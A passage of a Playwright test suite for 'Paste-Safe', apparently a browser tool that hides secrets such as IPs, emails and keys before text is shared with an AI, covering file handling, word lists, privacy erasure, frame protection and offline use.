    await expect(page.locator("#statHidden")).toHaveText("11");
  });
  test.afterEach(async ({ page }) => {
    expect(page.problems).toEqual([]);
  });

  test("copy adds a note for the AI unless switched off", async ({ page, context, browserName }) => {
    test.skip(browserName !== "chromium", "clipboard permissions are Chromium-only in Playwright");
    await context.grantPermissions(["clipboard-read", "clipboard-write"]);
    await page.locator("#copySafe").click();
    let clip = await page.evaluate(() => navigator.clipboard.readText());
    expect(clip.startsWith("Note: values in square brackets")).toBe(true);
    expect(clip).toContain("[AWS_KEY_1]");
    await page.locator("#withNote").uncheck();
    await page.locator("#copySafe").click();
    clip = await page.evaluate(() => navigator.clipboard.readText());
    expect(clip.startsWith("# Deploy failed")).toBe(true);
  });

  test("labels the AI changed slightly still come back", async ({ page }) => {
    await typeAnswer(page, "Rotate aws_key_1 and block [ip-2].");
    await expect(page.locator("#restored")).toHaveText("Rotate AKIAIOSFODNN7EXAMPLE and block 10.20.9.250.");
  });

  test("a chosen file is opened and checked", async ({ page }) => {
    await page.locator("#fileInput").setInputFiles({ name: "app.log", mimeType: "text/plain", buffer: Buffer.from("db at 10.1.2.3 mail a@b.io") });
    await expect(page.locator("#tool")).toHaveAttribute("data-stage", "copy");
    await expect(page.locator("#input")).toHaveValue("db at 10.1.2.3 mail a@b.io");
    await expect(page.locator("#safe")).toHaveText("db at [IP_1] mail [EMAIL_1]");
    await expect(page.locator("#status")).toHaveText("Opened app.log.");
  });

  test("a dropped file is opened", async ({ page }) => {
    await page.evaluate(() => {
      const dt = new DataTransfer();
      dt.items.add(new File(["host 10.9.8.7"], "drop.txt", { type: "text/plain" }));
      document.querySelector("#dropZone")?.dispatchEvent(new DragEvent("drop", { dataTransfer: dt, bubbles: true, cancelable: true }));
    });
    await expect(page.locator("#safe")).toHaveText("host [IP_1]");
  });

  test("binary files are refused", async ({ page }) => {
    await page.locator("#fileInput").setInputFiles({ name: "a.bin", mimeType: "application/octet-stream", buffer: Buffer.from([0, 1, 2, 0]) });
    await expect(page.locator("#status")).toHaveText("a.bin doesn't look like a text file.");
    await expect(page.locator("#statHidden")).toHaveText("11");
  });

  test("a large file is checked without freezing the page", async ({ page }) => {
    const line = "2026-10-15 conn from 10.20.4.17 user ops@acme-payments.io ok\n";
    await page.locator("#fileInput").setInputFiles({ name: "big.log", mimeType: "text/plain", buffer: Buffer.from(line.repeat(20_000)) });
    await expect(page.locator("#statHidden")).toHaveText("2", { timeout: 15_000 });
    await expect(page.locator("#safe")).toContainText("conn from [IP_1] user [EMAIL_1] ok");
    await expect(page.locator("#statPlain")).toBeVisible();
  });

  test("your own words are hidden and remembered", async ({ page }) => {
    await typeText(page, "invoice for Acme Payments");
    await openWords(page);
    await page.locator("#words").fill("Acme Payments");
    await expect(page.locator("#safe")).toHaveText("invoice for [PRIVATE_1]");
    // The page warns before a reload loses its labels; the test agrees to lose them.
    page.once("dialog", d => void (d.type() === "beforeunload" ? d.accept() : d.dismiss()));
    await page.reload();
    await page.locator("#input").fill("invoice for acme payments");
    await goTo(page, "copy");
    await expect(page.locator("#safe")).toHaveText("invoice for [PRIVATE_1]");
    await openWords(page);
    await expect(page.locator("#words")).toHaveValue("Acme Payments");
  });
  test("a word list can be imported, exported and started from a sample", async ({ page }) => {
    await openWords(page);
    await page.locator("#wordsFile").setInputFiles({ name: "team.txt", mimeType: "text/plain", buffer: Buffer.from("# our clients\nGlobex\nInitech\n") });
    await expect(page.locator("#status")).toHaveText("Imported 2 words from team.txt.");
    await typeText(page, "ticket from Globex");
    await expect(page.locator("#safe")).toHaveText("ticket from [PRIVATE_1]");
    await page.locator('[data-starter="clients"]').click();
    await expect(page.locator("#words")).toHaveValue(/Northwind Traders/);
    const [download] = await Promise.all([page.waitForEvent("download"), page.locator("#exportWords").click()]);
    const body = await (await download.createReadStream()).toArray().then(c => Buffer.concat(c).toString());
    expect(body).toContain("Globex");
    expect(body).not.toContain("ticket from");
  });
});

test.describe("privacy and terms", () => {
  test("the privacy page erases everything the site saved", async ({ page }) => {
    const problems = watchProblems(page);
    // Wait for the tool to load its saved settings, or it switches plain mode back off.
    await openExample(page);
    await openWords(page);
    await page.locator("#words").fill("Globex");
    await page.locator("#more summary").click();
    await page.locator("#plainMode + .toggle__track").click();
    await expect(page.locator("#plainMode")).toBeChecked();
    await expect.poll(() => page.evaluate(() => localStorage.getItem("paste-safe:words"))).toBe("Globex");
    await page.locator('.footer a[href="privacy.html"]').click();
    await expect(page.locator("h1")).toHaveText("Privacy");
    await page.locator("#eraseAll").click();
    await expect(page.locator("#eraseStatus")).toContainText("Erased");
    expect(await page.evaluate(() => Object.keys(localStorage).filter(k => k.startsWith("paste-safe:")))).toEqual([]);
    await page.goto("/");
    await expect(page.locator("#plainMode")).not.toBeChecked();
    expect(problems).toEqual([]);
  });

  test("the terms page opens and links back", async ({ page }) => {
    const problems = watchProblems(page);
    await page.goto("/terms.html");
    await expect(page.locator("h1")).toHaveText("Terms");
    const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
    expect(overflow).toBeLessThanOrEqual(0);
    await page.locator(".nav--doc a", { hasText: "Privacy" }).click();
    await expect(page.locator("#grievance")).toBeVisible();
    expect(problems).toEqual([]);
  });

  test("the footer pages share tabs, link back to the tool and fit the screen", async ({ page }) => {
    const problems = watchProblems(page);
    await page.goto("/");
    await page.locator('.footer a[href="changelog.html"]').click();
    await expect(page.locator("h1")).toHaveText("What's new");
    await expect(page.locator(".release").first()).toContainText("In progress");
    for (const [name, heading] of [["Security", "Security"], ["Source", "Source"], ["Terms", "Terms"], ["Privacy", "Privacy"], ["Changelog", "What's new"]]) {
      await page.locator(".nav--doc a", { hasText: name }).click();
      await expect(page.locator("h1")).toHaveText(heading);
      await expect(page.locator('.nav--doc a[aria-current="page"]')).toHaveText(name);
      const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      expect(overflow).toBeLessThanOrEqual(0);
    }
    await page.locator(".doc-back").click();
    await expect(page.locator("#input")).toBeVisible();
    expect(problems).toEqual([]);
  });
});

test.describe("framing", () => {
  test("the tool refuses to run inside another site's frame", async ({ page, baseURL }) => {
    for (const path of ["/", "/privacy.html"]) {
      await page.setContent(`<iframe src="${baseURL}${path}" width="800" height="400"></iframe>`);
      const frame = page.frameLocator("iframe");
      await expect(frame.getByRole("link", { name: "Open Paste-Safe" })).toBeVisible();
      await expect(frame.locator("textarea, button")).toHaveCount(0);
    }
  });

  test("a frame that blocks scripts gets text boxes that take nothing", async ({ page, baseURL }) => {
    await page.setContent(`<iframe sandbox="allow-forms allow-same-origin" src="${baseURL}/" width="800" height="400"></iframe>`);
    const boxes = page.frameLocator("iframe").locator("#input, #words, #answer");
    await expect(boxes).toHaveCount(3);
    for (const box of await boxes.all()) await expect(box).toBeDisabled();
  });
});

test.describe("install and offline", () => {
  test("the page opens offline after the first visit", async ({ page, context }) => {
    await openExample(page);
    await page.evaluate(() => navigator.serviceWorker.ready);
    await context.setOffline(true);
    await page.reload();
    await page.locator("#startExample").click();
    await expect(page.locator("#statHidden")).toHaveText("11");
    await expect(page.locator("#safe .redact").first()).toBeAttached();
  });

  test("the app manifest is linked", async ({ page }) => {
    await page.goto("/");
    const res = await page.request.get("/manifest.webmanifest");
    expect(res.ok()).toBe(true);
    expect((await res.json()).name).toBe("Paste-Safe");
  });
});
